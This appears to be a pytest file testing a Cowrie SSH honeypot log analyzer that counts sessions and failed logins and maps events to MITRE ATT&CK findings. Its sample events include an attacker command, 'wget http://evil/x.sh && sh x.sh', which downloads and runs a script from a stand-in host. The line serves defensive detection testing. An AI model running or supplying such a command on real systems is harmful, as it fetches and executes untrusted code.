"""Tests for streaming Cowrie honeypot log analysis."""

import gzip
import json

from src.sast.cowrie_analyzer import CowrieLogAnalyzer, main as cowrie_main

SAMPLE_EVENTS = [
    {"eventid": "cowrie.session.connect", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "timestamp": "2026-12-20T00:00:01Z"},
    {"eventid": "cowrie.login.failed", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "username": "root", "password": "x", "timestamp": "2026-12-20T00:00:02Z"},
    {"eventid": "cowrie.login.failed", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "username": "root", "password": "y", "timestamp": "2026-12-20T00:00:03Z"},
    {"eventid": "cowrie.login.failed", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "username": "GET / HTTP/1.1", "timestamp": "2026-12-20T00:00:04Z"},
    {"eventid": "cowrie.login.success", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "username": "root", "password": "x", "timestamp": "2026-12-20T00:00:05Z"},
    {"eventid": "cowrie.command.input", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "input": "wget http://evil/x.sh && sh x.sh", "timestamp": "2026-12-20T00:00:06Z"},
    {"eventid": "cowrie.session.file_download", "src_ip": "1.2.3.4", "session": "s1", "sensor": "fra-01",
     "protocol": "ssh", "url": "http://evil/x.sh", "timestamp": "2026-12-20T00:00:07Z"},
]


def _write_log(path, events, gz=False):
    data = "\n".join(json.dumps(e) for e in events) + "\nnot-json\n"
    if gz:
        with gzip.open(path, "wt", encoding="utf-8") as handle:
            handle.write(data)
    else:
        path.write_text(data, encoding="utf-8")


def test_cowrie_analyzer_aggregates_events(tmp_path):
    log = tmp_path / "cowrie.json"
    _write_log(log, SAMPLE_EVENTS)

    result = CowrieLogAnalyzer(max_findings_per_category=5).analyze_files([log])
    summary = result["summary"]
    assert summary["total_events"] == len(SAMPLE_EVENTS)
    assert summary["sessions"] == 1
    assert summary["unique_src_ips"] == 1
    assert summary["sensors"] == {"fra-01": len(SAMPLE_EVENTS)}
    assert summary["first_timestamp"] == "2026-12-20T00:00:01Z"
    assert summary["last_timestamp"] == "2026-12-20T00:00:07Z"
    assert summary["login_failed_attempts"] == 3

    rule_ids = {finding["check_id"] for finding in result["findings"]}
    assert "mitre.t1110" in rule_ids
    assert "mitre.t1190" in rule_ids
    assert "mitre.t1078" in rule_ids
    assert "mitre.t1059" in rule_ids
    assert "mitre.t1105" in rule_ids

    suspicious_cmd = next(f for f in result["findings"] if f["check_id"] == "mitre.t1059")
    assert suspicious_cmd["severity"] == "ERROR"
    assert suspicious_cmd["count"] == 1
    assert suspicious_cmd["src_ips"] == {"1.2.3.4": 1}
    assert suspicious_cmd["sensors"] == {"fra-01": 1}
    assert suspicious_cmd["sample_session"] == "s1"
    download = next(f for f in result["findings"] if f["check_id"] == "mitre.t1105")
    assert "http://evil/x.sh" in download["message"]
    assert download["count"] == 1
    assert download["protocols"] == {"ssh": 1}

    failed = next(f for f in result["findings"] if f["check_id"] == "mitre.t1110")
    assert failed["src_ip"] == "1.2.3.4"
    assert failed["count"] == 3
    assert failed["usernames"]["root"] == 2
    assert failed["first_seen"] == "2026-12-20T00:00:02Z"
    assert failed["last_seen"] == "2026-12-20T00:00:04Z"

    accepted = next(f for f in result["findings"] if f["check_id"] == "mitre.t1078")
    assert accepted["username"] == "root"
    assert accepted["count"] == 1


def test_cowrie_analyzer_reads_gzip_and_directory(tmp_path):
    _write_log(tmp_path / "cowrie.json.2026-12-20.gz", SAMPLE_EVENTS, gz=True)
    analyzer = CowrieLogAnalyzer()
    files = analyzer.collect_files(str(tmp_path))
    assert len(files) == 1
    result = analyzer.analyze_files(files)
    assert result["summary"]["total_events"] == len(SAMPLE_EVENTS)


def test_cowrie_analyzer_prefers_plain_when_gzip_copy_exists(tmp_path):
    _write_log(tmp_path / "cowrie.json.2026-12-19", SAMPLE_EVENTS)
    _write_log(tmp_path / "cowrie.json.2026-12-19.gz", SAMPLE_EVENTS, gz=True)
    files = CowrieLogAnalyzer.collect_files(str(tmp_path))
    assert [f.name for f in files] == ["cowrie.json.2026-12-19"]


def test_cowrie_cli_outputs_json(tmp_path):
    log = tmp_path / "cowrie.json"
    _write_log(log, SAMPLE_EVENTS)
    out = tmp_path / "report.json"
    assert cowrie_main([str(log), "--format", "json", "--output", str(out), "--max-findings", "3"]) == 0
    report = json.loads(out.read_text(encoding="utf-8"))
    assert report["summary"]["total_events"] == len(SAMPLE_EVENTS)
    assert len(report["findings"]) >= 5
